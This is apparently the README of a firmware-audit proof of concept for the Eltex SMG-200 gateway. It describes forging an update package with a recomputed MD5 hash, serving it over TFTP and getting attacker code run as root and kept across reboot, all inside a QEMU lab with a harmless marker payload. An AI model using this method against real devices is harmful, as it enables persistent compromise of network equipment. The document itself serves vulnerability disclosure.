# B09-28 — Eltex SMG-200 3.20.5.4900: PoC and lab scripts

Everything here was run on the Tsinghua server as an unprivileged user. Only Python's standard
library, `debugfs`, `mkfs.ext4`, `strings`, `qemu-system-aarch64` (10.2.1) and `tools/shot/shot.py`
are needed (`xref_pubkey.py` additionally needs the `iotverify` conda env: pyelftools + capstone).

| File | Purpose |
|---|---|
| `emu/extract.py` | unpack the vendor package (gzip -> tar -> `image/*`; initrd = 64-byte uImage header + gzip + ext2) and dump the update scripts with `debugfs` |
| `emu/forge.py` | build the two attacker packages from the vendor image files (differs in `fs/install`, `buildinfo`, and for the PoC also in the recomputed `image.hash`) |
| `emu/make_disk.py` | eMMC stand-in: one raw disk with four ext4 partitions (`/boot`, `/tmp/fs`, `/tmp/fs_upd`, `/tmp/disk`) |
| `emu/lab-init.sh` | lab PID 1, added as `/lab-init` to a *copy* of the vendor rootfs image: device aliases, root operator shell on virtio-console `hvc0`, then `exec /sbin/init` |
| `emu/build_lab.py` | runs forge + disk + initrd steps into `<work>` |
| `emu/vm_poc.py` | host driver: boots the vendor firmware, waits for vendor init, types control + PoC + reboot through `hvc0`, writes `transcript.txt`, `console.log`, `hvc0.raw`, `run.json` |
| `static_scan.py` | scans every ELF of the firmware for signature-verification imports / strings (own dynsym parser) |
| `xref_pubkey.py` | lists the functions that call `RSA_public_decrypt` / `PEM_read_PUBKEY` (license code in `mgapp` / `cfgmngr`) |
| `make_shots.py` | copies the run's evidence to `emulation_evidence/glm_run/` and renders `image/*.png` |

## Reproduce

```sh
FW=/home/tangzhizhuo/FirmwareUpdateAudit/downloads/batch_09/eltex/smg200_firmware_3.20.5.4900.bin
cd <report_dir> && mkdir -p _work
python3 -I poc/emu/extract.py  "$FW" _work            # ~2 s
python3 -I poc/emu/build_lab.py _work                  # forge + eMMC + lab initrd, ~1 min
python3 -I poc/emu/vm_poc.py   _work _work/out/run     # one VM, ~4 min: control, PoC, reboot
mkdir -p _work/rootfs_full                                               # whole rootfs tree for the scan
debugfs -R "rdump / $PWD/_work/rootfs_full" _work/disk > /dev/null 2>&1  # (chown errors are harmless)
python3 -I poc/static_scan.py  _work/rootfs_full _work/payload > _work/static_scan.txt
python3 -I poc/make_shots.py   _work/out/run _work     # evidence + screenshots
rm -rf <report_dir>/_work                               # required at the end
```

`vm_poc.py` options: `--skip-control`, `--skip-reboot`. It always terminates its own QEMU
(`-name B09-28-poc`) and prints leftover processes of that name.

## What the guest does (typed by `vm_poc.py` on the operator console)

```sh
/usr/local/scripts/get_firmware tftp smg200_firmware_tampered_stale_hash.bin 192.168.1.1   # control -> exit 3
/usr/local/scripts/get_firmware tftp smg200_firmware_tampered.bin 192.168.1.1             # PoC    -> exit 0
md5sum /boot/image/* /tmp/fs/install
reboot -f
cat /etc/lab_poc_marker /tmp/disk/lab/proof_after_reboot.txt
```

`192.168.1.1` is QEMU's built-in TFTP server (`-netdev user,...,restrict=on,tftp=<work>/tftp`), i.e.
the attacker's TFTP server in this lab. `get_firmware` is the unmodified vendor downloader; it
downloads to `/tmp/firmware/firmware.tar.gz` and runs the unmodified vendor `/usr/local/scripts/test_firmware`.

## Forged package (`forge.py`)

* `smg200_fs` (tar.gz of `./fs/*`): five lines inserted after the shebang of `./fs/install` (three
  commands framed by two comment lines): they print and write
  `B09-28-PoC: attacker code executed as [$(id)] ...` to `/etc/lab_poc_marker`
  and to `/tmp/disk/lab/proof_after_reboot.txt` (persistent data partition).
* `buildinfo`: one extra line `POC=B09-28-tampered-package (attacker modified)` — it is copied to
  `/boot/image/buildinfo` by `test_firmware`, so the staged boot partition can be identified.
* `image.hash` = `md5(buildinfo + smg200_devtree + smg200_fs + smg200_fs_upd + smg200_initrd +
  smg200_kernel + version)`, the C-locale `cat * | md5sum` order of `test_firmware:147`. The vendor
  value `75f793faf961a04768cae50e5aa4ede9` was reproduced from the original files first.
* `smg200_firmware_tampered_stale_hash.bin` = same content, `image.hash` left at the vendor value (control).

## Lab deviations from real hardware (none touches vendor code inside the guest)

* eMMC = virtio-blk disk, `/dev/mmcblk0[p1-4]` are symlinks to `/dev/vda[1-4]` created by `/lab-init`.
* Operator console = second serial line (virtio console `hvc0`); the PoC commands are the same the
  CLI `firmware update tftp <file> <server>` (clish `root-view.xml:140`) runs, plus the reboot the
  Web UI / `update_and_reboot` variants perform.
* U-Boot is not emulated: after the guest reboot QEMU loads the *original* kernel/initrd, so the
  replaced files in `/boot/image` are verified by md5 only.
* No board hardware: `mgapp` reports `unable to initialize hardware` (as in the Codex bring-up);
  irrelevant for the update path.
